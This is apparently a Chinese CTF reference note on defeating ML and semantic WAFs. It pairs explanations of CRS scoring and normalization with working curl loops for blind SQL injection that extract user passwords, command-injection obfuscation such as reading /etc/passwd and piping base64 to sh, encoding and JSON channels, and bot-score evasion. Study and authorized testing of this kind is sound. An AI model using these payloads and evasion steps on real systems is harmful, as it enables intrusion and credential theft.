---
title: "CTF Web - 机器学习与语义 WAF 对抗"
categories: ["web"]
topics:
  - "ML WAF 的输入表示与特征工程"
  - "语义引擎的规范化变换链"
  - "SQL 注入的语义等价改写"
  - "命令注入的等价形式与混淆"
  - "Bot Score 与速率身份层"
  - "模型阈值、误报反馈与复核"
signals:
  - "拦截页没有规则 ID，只给 Ray ID 与 cf-mitigated: challenge"
  - "同一语义的多种写法（OR 1=1 与 OR 2>1）拦截结果一致"
  - "重复发送同一请求，拦截率约 70% 而非稳定 100%"
  - "放行请求耗时 30–80ms，被拦请求 200–900ms 后才返回 403"
  - "参数值插入注释或换行后被放行，但后端报 SQL 语法错误"
  - "application/json 提交同样载荷不被拦，表单提交被拦"
  - "响应头出现 X-Sucuri-ID 或 X-Akamai-Request-ID"
  - "触发 429 且 Retry-After 随请求速率变化"
load_when: "简单变形（大小写、注释、编码）对目标 WAF 全部无效、命中与否带随机性时加载本文：判定它是语义还是模型型，再决定用等价改写还是身份层规避"
---

# CTF Web - 机器学习与语义 WAF 对抗

> **适用版本**：ModSecurity v2.9.x + CRS 3.3/4.x、Coraza 2.x、Cloudflare WAF（托管规则 + Bot Management）、AWS WAF v2、阿里云 WAF 3.0、腾讯云 WAF；后端以 MySQL 8.0/8.4、PostgreSQL 16、PHP 8.1–8.3、bash 5.2 为基线。
> **最后更新**：2026-12-13
> **覆盖**：正则/语义/模型三类 WAF 的可观察差异、输入表示与规范化假设、SQL 与命令注入的语义等价改写、行为与身份层判定、检测侧日志字段与统计验证脚本。
> **参考**：见文末「参考来源」；CRS 规则号与变换名可在本地 `rules/` 与文档中直接核对，模型侧阈值均为厂商默认值的量级描述，具体值以控制台为准。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

对抗语义/ML WAF 的第一步不是构造载荷，而是**用对照组测出它到底在看什么**。正则型对同一字符串永远一致；语义型在规范化后一致，但换 token 顺序仍可能命中；模型型对语义等价写法敏感、对字符级噪声不敏感，且同一请求的判定会抖动。下表是可观察信号到判断的映射。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 拦截页只有 `Ray ID`、`cf-mitigated: challenge`，无规则号 | 托管规则或被托管规则包装的语义引擎 | 不追规则号，改测等价改写与身份层 |
| `' OR 1=1-- ` 与 `' OR 2>1-- ` 都被拦，且响应时间接近 | 判据是语义而非字面量 | 进入等价改写（`BETWEEN`/`LIKE`/`CASE`） |
| 同一请求重复 10 次，3 次放行 7 次拦截 | 概率模型或带信誉加权的判定 | 用统计而非单次结果下结论，见验证脚本 |
| 被拦请求延迟 200–900ms，放行 30–80ms | 拦截路径上有推理/外部查询开销 | 用延迟分布区分「规则命中」与「模型命中」 |
| `SEL/**/ECT` 被拦、`SELECT` 也被拦 | 去注释后仍还原为关键字（语义层） | 注释类变形对这个目标无效，别再堆 |
| `application/json` 放行、`x-www-form-urlencoded` 被拦 | WAF 只对表单做解析与检测 | 改传输形态，见「常见变体」第 6 条 |
| 放行后应用报 `You have an error in your SQL syntax` | WAF 未命中，后端解析器已到达 | 说明载荷形态可过，转布尔/时间盲注取数 |
| 参数值长度 >4KB 时直接被拦 | 长度/熵特征触发「混淆」分类器 | 拆包、缩短、降低熵（去掉 base64 大块） |
| `X-Forwarded-For` 改成内网地址后放行 | 源 IP 白名单或信誉加权 | 记录该行为，作为后续所有测试的前置条件 |
| 首次请求 403，带 Cookie 重放 200 | 人机/挑战通过后放行 | 先过挑战拿 Cookie，再复用会话 |
| 触发 429 且 `Retry-After` 递增 | 速率层，与内容检测独立 | 降速并随机化间隔，别把 429 当内容拦截 |

一个常见误判：把 `403 + 挑战页` 当成「载荷被识别」。挑战页的判据是浏览器指纹与信誉，跟 URL 里的 `'` 无关；验证方式是发一个完全无害但同样「可疑」的请求（如超长参数），若也被挑战，则是身份层而非内容层。

## 核心知识点

### 三类 WAF 的判定逻辑与可观察差异

| 类型 | 判定方式 | 典型实现 | 可观察特征 | 绕过成本 |
| --- | --- | --- | --- | --- |
| 正则/规则 | 逐条正则或字符串匹配，命中即拦 | ModSecurity + CRS、nginx `map` | 稳定 100% 拦截、延迟低、日志有规则 ID | 低：编码/注释/大小写 |
| 语义/词法 | 先规范化再 token 化，按语法结构判定 | CRS 的 `@detectSQLi`（libinjection）、云 WAF 语义引擎 | 换字面量仍拦、换结构才可能过 | 中：需等价改写 |
| 模型/分类器 | 特征向量 → 打分 → 阈值 | 云厂商 ML 引擎、Bot Score | 判定抖动、延迟高、无规则号 | 高：要同时骗过语义与统计特征 |

CRS 的异常评分模型是理解「语义型」的最好样本：每条规则命中后累加 `tx.inbound_anomaly_score`（critical 5、error 4、warning 3、notice 2），默认入站阈值 `tx.inbound_anomaly_score_threshold=5`，达到即 403（`SecDefaultAction` 决定是 `deny` 还是 `pass`）。这意味着**一条 critical 规则就能单独触发拦截**，而 notice 级需要叠加——所以「只触发一条低分规则」的载荷在评分制下是安全的，这个性质常被用来做渐进式探测。

### 模型看的是什么：四种输入表示

1. **字符 n-gram + 线性/浅层模型**：把请求值切成 3–5 字符片段做 TF-IDF，再线性分类。它对字符级混淆（大小写、`/**/`、`%20`）**无效**，因为这些变换在 n-gram 空间里仍保留大量恶意片段；但它在长值上会被稀释，把载荷拆到多个参数里可以降低单值分数。
2. **词/token 级**：按分隔符切词后匹配词表。`UNION`、`SELECT`、`SLEEP` 是强特征；把关键字拆成 `UNI/**/ON` 若在切词前没有去注释，反而制造了新的可疑 token，可能更糟。
3. **AST / 语法树**：先解析成 SQL 语法树再匹配结构。`SEL/**/ECT` 在词法阶段就被还原为 `SELECT`，因此这类变形对 AST 模型完全无效；能过的只有**语法结构等价**的改写（`BETWEEN`、`EXISTS`、`CASE`）。
4. **请求级统计特征**：参数个数、总长度、字符类别比例、熵、header 顺序、是否含 base64 blob、URI 深度。这类特征解释了「为什么加了 8KB 随机垃圾反而更容易被拦」——高熵+长参数本身就是特征。

关键结论：**字符级混淆打不过语义模型，语义改写打不过统计特征**。有效的顺序是先降统计可疑度（缩短、降熵、拆参数），再做语义等价改写。

### 规范化变换链与它的假设

ModSecurity/CRS 的变换是**按规则中列出的顺序**依次应用的，常见链为 `t:urlDecodeUni,t:htmlEntityDecode,t:jsDecode,t:cssDecode,t:removeComments,t:removeNulls,t:compressWhitespace,t:lowercase`。其中 `t:urlDecodeUni` 解一层 `%XX` 与 `%uXXXX`，`t:removeComments` 删 `/* */` 与 `--` 到行尾，`t:none` 清空之前的所有变换。

绕过的前提是**两侧解码层数不一致**：

- WAF 解 1 层、后端解 2 层 → 二次编码 `%2527` 在 WAF 侧仍是 `%27`（看起来无害），后端解成 `'`。
- WAF 解 2 层、后端解 1 层 → 反过来，`%25%32%37` 在 WAF 侧变成 `'` 被拦，后端只看到 `%27`，此时该路径不通。
- WAF 只对 `application/x-www-form-urlencoded` 做解码，JSON body 原样透传 → 把载荷放进 JSON 字符串，用 `\u0027` 表达引号。

判定方法：发一个只由编码层数区分的梯度（`'`、`%27`、`%2527`、`%252527`），看哪一档开始被拦，那一档就是 WAF 的解码深度；再用后端报错确认后端的深度。两者不一致处即通道。

### SQL 注入的语义等价改写

语义模型的判据是「这段 SQL 是否在做注入该做的事」，所以改写目标是**保持语义、换掉被模型记住的结构**。

| 原结构 | 等价写法 | 对正则 | 对 AST/语义 | 备注 |
| --- | --- | --- | --- | --- |
| `OR 1=1` | `OR 2>1`、`OR 'a'='a'` | 常过 | 可能仍拦 | 恒真结构太典型 |
| `OR 1=1` | `OR 1 BETWEEN 1 AND 1` | 过 | 较易过 | 引入 `BETWEEN` 改变树形 |
| `AND ASCII(SUBSTR(x,1,1))>77` | `AND (SELECT x) REGEXP '^M'` | 过 | 较易过 | 布尔盲注换比较原语 |
| `UNION SELECT 1,2,3` | `UNION(SELECT 1,2,3)` | 过 | 视解析器 | 括号改变 token 序列 |
| `SLEEP(3)` | `BENCHMARK(5000000,MD5('a'))` | 常过 | 可能拦 | 时间盲注换函数 |
| `SLEEP(3)` | 大表笛卡尔积 / `information_schema` 重查询 | 过 | 难拦 | 无特征函数，靠数据量拖时间 |
| `information_schema.tables` | `sys.schema_table_statistics`（MySQL 8） | 过 | 视规则 | 换元数据视图 |
| 子查询取数 | `EXISTS(SELECT 1 FROM ...)` | 过 | 需重写结构 | 适合布尔盲注 |

MySQL 8.0 的版本注释 `/*!50000 ... */` 会被服务端执行，但 `t:removeComments` 会把它整段删掉——这造成一个**方向性差异**：WAF 看到的是删注释后的空洞，后端执行的是注释内代码。这类差异在语义模型上尤其有效，因为删注释后的文本已经不像注入。

### 命令注入的等价形式

命令注入的语义模型通常看「是否拼出了一个会执行外部命令的字符串」，因此有效变形都围绕**绕过词法边界**而非替换关键字。

- 空白：`${IFS}`（bash/sh 都有）、`$IFS$9`（`$9` 为空位置参数，起分隔作用）、`<` 重定向（`cat</etc/passwd`，`<` 后不需要空格）、`%09`（仅当上层把 `%09` 解码成 TAB 且 shell 接受）。
- 关键字：`c'a't`、`c"a"t`、`wh$@oami`、`/bin/c?t`、`/???/c?t`、`${PATH:0:1}bin${PATH:0:1}cat`（`${PATH:0:1}` 取 PATH 首字符，默认是 `/`）。
- 整体编码：`echo <base64> | base64 -d | sh`、`printf '\x63\x61\x74'`、`xxd -r -p`、`$'\x63\x61\x74'`（bash ANSI-C quoting）。
- 解释器替代：`busybox sh -c`、`perl -e`、`python3 -c`、`awk 'BEGIN{system("...")}'`、`php -r`。

语义模型对「等价」很敏感：`cat$IFS/etc/passwd` 与 `cat /etc/passwd` 在 token 化后是同一个命令，仅当模型只做字符串特征时才可能过。**能稳定过语义模型的是编码链**（base64/printf），因为解码动作发生在 shell，WAF 侧看到的是无意义字符；代价是这类 blob 会触发熵/混淆特征，需要配合长度控制。

### 行为层：Bot Score、速率与身份

内容层之外还有一层与载荷无关的判定，它决定「同样载荷为什么换台机器就过」：

- **Bot Score**：Cloudflare 以 1–99 打分，数值越低越像自动化（公开文档口径为 <30 视为自动化流量，30–99 为人工/可疑区间）。它综合 IP 信誉、UA、TLS/JA4 指纹、header 顺序、JS 挑战结果，与 URL 内容无关。
- **速率与间隔**：固定 `sleep 1` 的请求间隔方差接近 0，是典型的脚本特征；随机化间隔（如 0.6–2.4s 均匀分布）比固定间隔更「像人」。
- **身份连续性**：没有 Cookie 的连续请求、每个请求换 UA、TLS 指纹与 UA 不匹配（`curl` 的 JA3 配 Chrome UA），都会单独触发挑战。
- **检测侧字段**：Cloudflare 的 `cf-ray`、`cf-mitigated`；AWS WAF 的 `terminatingRuleId`、`ruleGroupList`、`rateBasedRuleList`；ModSecurity audit log 的 `A`/`H`/`I` 段；应用侧 `X-Forwarded-For` 与真实源 IP 的差异。

一个反直觉的点：过挑战后拿到的 `cf_clearance` 是有时效且绑定指纹的，直接复用到另一个 IP/UA 会立刻失效。CTF 里若目标是云 WAF，优先找**未接入 WAF 的路径**（同源 IP、内网端口、静态资源子域），比攻内容层便宜得多。

## 攻击链与解题流程

### Step 1 建立统计基线
**目的**：把「单次 403」变成「拦截率 + 延迟分布」，否则无法区分内容拦截、速率限制与挑战。
**命令**：

```bash
# 对同一无害请求打 20 次，记录状态码与耗时，作为对照
for i in $(seq 20); do
  curl -sS -o /dev/null -w '%{http_code} %{time_total}\n' \
    'http://T/item?id=1' -H 'User-Agent: Mozilla/5.0 ...'
done | sort | uniq -c | sort -rn
```

**失败分支**：若 20 次全是 403，说明连基线都被拦（IP 信誉或未过挑战），先解决身份层；若出现 429，先按 `Retry-After` 退避，否则后续所有统计都失真。

### Step 2 定位检测覆盖面
**目的**：找出 WAF「不看」的字段或编码，用最小代价拿通道，而不是硬碰内容规则。
**命令**：

```bash
# 同一载荷分别放 query / body-form / body-json / header / cookie
U='http://T/item?id=1'
P="1' AND 1=1-- -"
curl -sS -o /dev/null -w 'query %{http_code}\n' --get "$U" --data-urlencode "id=$P"
curl -sS -o /dev/null -w 'form  %{http_code}\n' -d "id=$P" "$U"
curl -sS -o /dev/null -w 'json  %{http_code}\n' -H 'Content-Type: application/json' \
     --data "{\"id\":\"$P\"}" "$U"
curl -sS -o /dev/null -w 'hdr   %{http_code}\n' -H "X-Id: $P" "$U"
```

**失败分支**：若四种形态全 403，但把 `--data-urlencode` 的值改成 `\u0027` 转义后放行，说明 JSON 解码发生在检测之后，改用 JSON 转义通道；若 header 放行但应用不读 header，则该通道无价值，回到内容层。

### Step 3 变形梯度：从字符级到语义级
**目的**：用一维梯度确定「哪一层在拦」，避免把语义模型当正则打。
**命令**：

```bash
python3 waf_probe.py --url 'http://T/item' --param id \
  --payloads payloads.txt --repeat 5 --out grad.json
# payloads.txt 每行一个同语义变体，从 ' OR 1=1-- - 到 ' OR 1 BETWEEN 1 AND 1-- -
```

**失败分支**：若所有字面量变体都被拦、仅结构改写偶过，判定为语义型，进入 Step 4；若连恒真都被拦且延迟 500ms+，判定为模型型，先做降熵/缩短再改写。

### Step 4 语义等价改写与取数
**目的**：在通过的形态上建立可重复的取数原语（布尔、时间、报错），而不是追求「一条万能 payload」。
**命令**：

```bash
# 布尔盲注：用 REGEXP 替代 ASCII 比较，逐字符判定
for c in a b c 1 2 3; do
  curl -sS -G 'http://T/item' --data-urlencode "id=1' AND (SELECT password FROM users LIMIT 1) REGEXP '^$c'-- -" \
    | grep -q 'in stock' && echo "hit: $c"
done
# 时间盲注：BENCHMARK 替代 SLEEP，三次取中位数
for i in 1 2 3; do curl -sS -o /dev/null -w '%{time_total}\n' -G 'http://T/item' \
  --data-urlencode "id=1' AND BENCHMARK(3000000,MD5('a'))-- -"; done
```

**失败分支**：若布尔判定无差异但时间有差异，说明结果不反射到页面，改纯时间盲注；若 `BENCHMARK` 被拦而 `SLEEP` 也拦，改用重查询（`information_schema` 笛卡尔积）并降低次数避免超时。

### Step 5 身份层收敛与复现
**目的**：确认「能过」不是偶然的挑战通过，把成功率稳定到可复现水平再取 flag。
**命令**：

```bash
# 固定会话 + 随机间隔 + 真实 UA，统计 10 次成功率
J=cookies.txt; rm -f $J
curl -sS -c $J -b $J -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...' 'http://T/' -o /dev/null
ok=0; for i in $(seq 10); do
  sleep $(python3 -c 'import random;print(round(random.uniform(0.6,2.4),2))')
  code=$(curl -sS -b $J -c $J -o /dev/null -w '%{http_code}' -G 'http://T/item' \
    --data-urlencode "id=1' AND 1=1-- -")
  [ "$code" = 200 ] && ok=$((ok+1))
done; echo "pass=$ok/10"
```

**失败分支**：若 pass 只有 2–3/10，说明仍在概率判定区，改「少量高价值请求」策略（每次只取 1 bit，避免触发速率）；若某次突然全拦，检查是否 UA/TLS 与 Cookie 绑定被判定为复用。

## 常见变体与绕过

1. **注释内嵌**（`SEL/**/ECT`、`/*!50000SELECT*/`）→ 适用：WAF 未做去注释，或做了但后端也执行注释 → 与主线差异：依赖两侧对注释的处理差异，对 AST 模型基本无效。
2. **二次编码**（`%2527`、`%25%32%37`）→ 适用：WAF 解码层数少于后端 → 差异：不改语义，只改字节；判定方式是编码梯度。
3. **JSON 转义**（`\u0027`、`\u0055NION`）→ 适用：WAF 只解析表单，JSON 原样透传 → 差异：把检测面从 body 挪到「WAF 不解码的那一层」。
4. **参数污染/HPP**（`id=1&id=1'`）→ 适用：WAF 取第一个值、框架取最后一个 → 差异：同一请求里放两套值，各自服务一个解析器。
5. **multipart 伪字段**（非法 `boundary`、字段名带 `[]`、`filename` 里塞载荷）→ 适用：WAF 的 multipart 解析器与框架不一致 → 差异：载荷不落在 WAF 认为的 value 里。
6. **传输形态切换**（`application/graphql`、`text/plain`、`application/xml`）→ 适用：规则只覆盖 `application/json` 与表单 → 差异：content-type 决定解析器，解析器决定检测面。
7. **降熵拆分**（长 base64 拆成多段、用短变量拼接）→ 适用：触发熵/长度特征 → 差异：不绕过语义规则，只绕过统计特征，常需与语义改写叠加。
8. **等价函数替换**（`SLEEP` → `BENCHMARK`、`SUBSTR` → `MID`/`LEFT`、`ASCII` → `ORD`）→ 适用：模型记住了函数名 → 差异：保持语义，换词表项。
9. **`CASE WHEN` 盲注**（`AND CASE WHEN (cond) THEN 1 ELSE 0 END`）→ 适用：布尔判定被拦但表达式求值仍在 → 差异：把布尔结果编码进算术而非比较。
10. **HTTP/2 伪头与重复头**（重复 `:path`、大小写混用的 `content-length`）→ 适用：CDN 的 h2 解析器与源站 h1 转换点不一致 → 差异：属协议层，需先确认目标支持 h2 且 CDN 做了降级。
11. **静态路径穿越检测**（`/api/../item`、`/./item`、`;jsessionid=`）→ 适用：WAF 按路径前缀放行 → 差异：不改载荷，改路径归一化结果。
12. **速率整形**（随机间隔 + 固定会话 + 复用连接）→ 适用：判定来自 Bot Score/速率 → 差异：完全不动载荷，只动时序，用于把 70% 成功率抬到 95%+。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 |
| --- | --- | --- |
| `wafw00f` | 识别 WAF 厂商与部署形态 | `-a`（全探测）、`-p`（代理） |
| `sqlmap` | 注入点确认与 tamper 链试验 | `--tamper=`、`--random-agent`、`--delay`、`--technique=B` |
| `sqlmap` tamper | 逐个试编码/注释策略 | `between`、`randomcase`、`space2comment`、`charencode`、`modsecurityversioned` |
| `ffuf` | 路径/参数覆盖面与状态码差异 | `-mc all -fc 403`、`-rate`、`-H` |
| `curl-impersonate` | 让 TLS/JA3 与浏览器一致 | `--ciphers`、`--tls-max`、`-H 'sec-ch-ua:'` |
| `mitmproxy` | 观察挑战流程与 Cookie 下发 | `-w flow.dump`、`http2` 设置 |
| `nuclei` | 批量指纹与已知误配 | `-t waf-detect`、`-rl`（限速） |
| `jq` | 快速比对 JSON 响应差异 | `-c`、`--arg` |
| `hyperfine` | 时间盲注的延迟统计 | `--runs 5 --warmup 1` |
| `libinjection`（`sqli` 命令行） | 本地复现 CRS `@detectSQLi` 的判定 | 直接喂字符串看是否判为注入 |
| `bash` 5.2 | 验证 `$IFS`/brace expansion 等原语 | `bash -c 'printf %s cat$IFS/etc/passwd'` |
| `ModSecurity` + CRS | 本地搭对照，读 `debug.log` 的变换中间态 | `SecDebugLogLevel 9`、`--rule` 单测 |

可复制的统计脚本：对每个变体重复 N 次，输出「放行率 / 中位延迟 / 状态码分布」，用于区分语义拦截与概率拦截。

```python
#!/usr/bin/env python3
# waf_probe.py —— 变体 × 重复 的拦截率与延迟统计（仅用于授权测试）
# 用法: python3 waf_probe.py --url http://T/item --param id --payloads p.txt --repeat 10
import argparse, json, statistics, time, urllib.parse
import requests

def run(url: str, param: str, payload: str, repeat: int) -> dict:
    """对单个载荷重复发送：记录状态码、耗时、响应体指纹，统计放行率"""
    codes, times, bodies = [], [], []
    for _ in range(repeat):
        t0 = time.perf_counter()
        # 用 params= 让 requests 负责编码，避免手工编码引入额外变量
        r = requests.get(url, params={param: payload}, timeout=20)
        times.append((time.perf_counter() - t0) * 1000)
        codes.append(r.status_code)
        bodies.append(len(r.content))
        time.sleep(0.4)                    # 固定短间隔，减少速率层干扰
    passed = sum(1 for c in codes if c < 400)
    return {"payload": payload, "pass_rate": round(passed / repeat, 2),
            "codes": {str(c): codes.count(c) for c in set(codes)},
            "median_ms": round(statistics.median(times), 1),
            "body_len_set": sorted(set(bodies))[:5]}

def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True)
    ap.add_argument("--param", default="id")
    ap.add_argument("--payloads", required=True)
    ap.add_argument("--repeat", type=int, default=8)
    ap.add_argument("--out", default="grad.json")
    a = ap.parse_args()

    results = []
    for line in open(a.payloads, encoding="utf-8"):
        p = line.rstrip("\n")
        if not p or p.startswith("#"):
            continue
        results.append(run(a.url, a.param, p, a.repeat))
        print(json.dumps(results[-1], ensure_ascii=False))

    # 判读：pass_rate 在 0 与 1 之间 = 概率判定；全 0 且 median_ms 高 = 模型拦截
    open(a.out, "w", encoding="utf-8").write(
        json.dumps(results, indent=2, ensure_ascii=False))
    stable = [r for r in results if r["pass_rate"] in (0.0, 1.0)]
    print(f"\n确定性判定 {len(stable)}/{len(results)}，其余为抖动区间")

if __name__ == "__main__":
    main()
```

读数方法：`pass_rate` 全 0 且 `median_ms` 明显高于基线 → 模型/语义拦截；`pass_rate` 在 0.2–0.8 → 概率或信誉加权，先修身份层；某变体 `pass_rate=1.0` 而语义等价 → 该变体即通道，回到 Step 4 取数。

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 用单次 403 判定「载荷被封」 | 重放同一请求有时 200，结论反复 | 同一请求打 10 次统计 `pass_rate`，见上脚本 |
| 把挑战页当内容拦截 | 换成无害长参数也被拦 | 发一个与注入无关但同样「异常」的请求做对照 |
| 在语义模型上堆注释变形 | `SEL/**/ECT` 仍拦，误以为还有更强变形 | 先测 `SELECT` 原形是否被拦；两者同拦即语义层，转等价改写 |
| 忽略长度/熵特征 | 加了 base64 大块后成功率反降 | 对比「短载荷」与「短载荷+8KB 随机后缀」的 pass_rate |
| WAF 与后端解码层数搞反 | 二次编码越编越拦 | 用 `'` / `%27` / `%2527` 梯度定位 WAF 深度，再看后端报错确认 |
| 时间盲注用单次判定 | 偶发 3s 被当命中，取数全错 | 三次取中位数，且与基线差 >2s；`BENCHMARK` 与重查询交叉验证 |
| 过挑战后跨 IP 复用 Cookie | 立刻 403，误判载荷失效 | 同 IP 同 UA 重放对照；`cf_clearance` 绑定指纹 |
| 忽略 `t:removeComments` 的顺序 | 以为注释能藏关键字，实际被删后仍命中 | 本地起 ModSecurity + CRS，`SecDebugLogLevel 9` 看变换后的中间串 |

## 进阶方向

1. **本地复现 CRS 判定链**：用 ModSecurity + CRS 起一个容器，开 debug log，逐条观察 `t:` 变换后的字符串，这比在真实目标上盲试快一个数量级。
2. **libinjection 源码**：读它的 tokenizer 与 SQL 语法状态机，理解「fingerprint」如何生成，就能推断哪类等价改写会改变指纹。
3. **模型特征工程**：读云厂商公开的 Bot Management 文档与 Bot Score 区间说明，理解哪些信号与内容无关，从而把「内容对抗」和「身份对抗」分开做。
4. **协议层差异**：HTTP/2 伪头、`Transfer-Encoding` 与 `Content-Length` 的双解析，是 2025 年 WAFFLED 类研究的核心；读 RFC 9110/9112 与各代理的解析实现差异。
5. **对抗样本的迁移性**：研究字符级扰动为什么对词袋模型有效、对 Transformer 无效，能解释「为什么有的题加个 `%0a` 就过，有的题怎么改都不过」。

## 参考来源

- [OWASP ModSecurity Core Rule Set 仓库](https://github.com/coreruleset/coreruleset) （访问于 2026-12-13）
- [OWASP CRS 文档（变换与异常评分）](https://coreruleset.org/docs/) （访问于 2026-12-13）
- [ModSecurity 参考手册（Wiki）](https://github.com/owasp-modsecurity/ModSecurity/wiki) （访问于 2026-12-13）
- [sqlmap Tamper Scripts 列表](https://github.com/sqlmapproject/sqlmap/wiki/Tamper-scripts) （访问于 2026-12-13）
- [Cloudflare WAF 文档](https://developers.cloudflare.com/waf/) （访问于 2026-12-13）
- [AWS WAF 开发者指南](https://docs.aws.amazon.com/waf/latest/developerguide/what-is-aws-waf.html) （访问于 2026-12-13）
- [PortSwigger - SQL 注入速查表](https://portswigger.net/web-security/sql-injection/cheat-sheet) （访问于 2026-12-13）
- [MySQL 8.0 参考手册 - 运算符与函数](https://dev.mysql.com/doc/refman/8.0/en/operators.html) （访问于 2026-12-13）
- [GNU Bash 手册 - Shell 展开与分词](https://www.gnu.org/software/bash/manual/bash.html) （访问于 2026-12-13）
